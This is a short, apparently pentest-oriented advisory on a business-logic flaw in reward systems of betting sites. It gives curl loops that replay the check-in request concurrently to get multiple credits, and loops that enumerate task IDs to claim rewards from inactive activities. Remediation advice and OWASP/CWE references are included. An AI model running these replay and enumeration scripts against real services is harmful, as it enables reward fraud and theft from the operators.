---
title: Check-in / Task Reward Mass Farming (Missing Idempotency and Rate Control)
cve: None (business logic)
severity: high
cvss: 7.8
product: In-house activity system (gambling/turnkey betting sites)
versions: Any
ports: 80, 443
keywords: check-in, task, reward, farming, idempotency, concurrency
entry: /api/activity/sign, /api/task/claim
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
POST /api/activity/sign     {"actId":1}
POST /api/task/claim        {"taskId":12}
GET  /api/activity/list
```

## Prerequisites

- A regular account; capture the check-in/reward claim request.

## PoC

```bash
# 1) Sign in normally once, note the balance
curl -s -X POST https://target/api/activity/sign -H "Authorization: Bearer <t>" -d '{"actId":1}'

# 2) Concurrent replay 20 times (same parameters) — missing idempotency means repeated crediting
for i in $(seq 1 20); do
  curl -s -X POST https://target/api/activity/sign -H "Authorization: Bearer <t>" -d '{"actId":1}' &
done; wait
# Verdict: balance increase = 20x check-in reward = hit

# 3) Enumerate unopened activities by varying actId
for a in $(seq 1 50); do curl -s -X POST https://target/api/task/claim -H "Authorization: Bearer <t>" -d "{\"taskId\":$a}"; done
```

## Exploitation Steps

1. First confirm the baseline with a single request;
2. Concurrent replay (HTTP/2 single-packet is more reliable, or use xargs -P);
3. Enumerate by varying actId/taskId to find activities that are "not started/ended";
4. Evidence: before/after balance comparison + request count (farm only enough to prove impact; don't actually withdraw).

## Remediation and Mitigation

- Unique index on claim records (user_id + act_id + date); add distributed locks and rate limiting to the endpoint.
- Validate the activity state machine (reject "not started/ended" outright).

## References

- OWASP WSTG-BUSL-04; CWE-837.
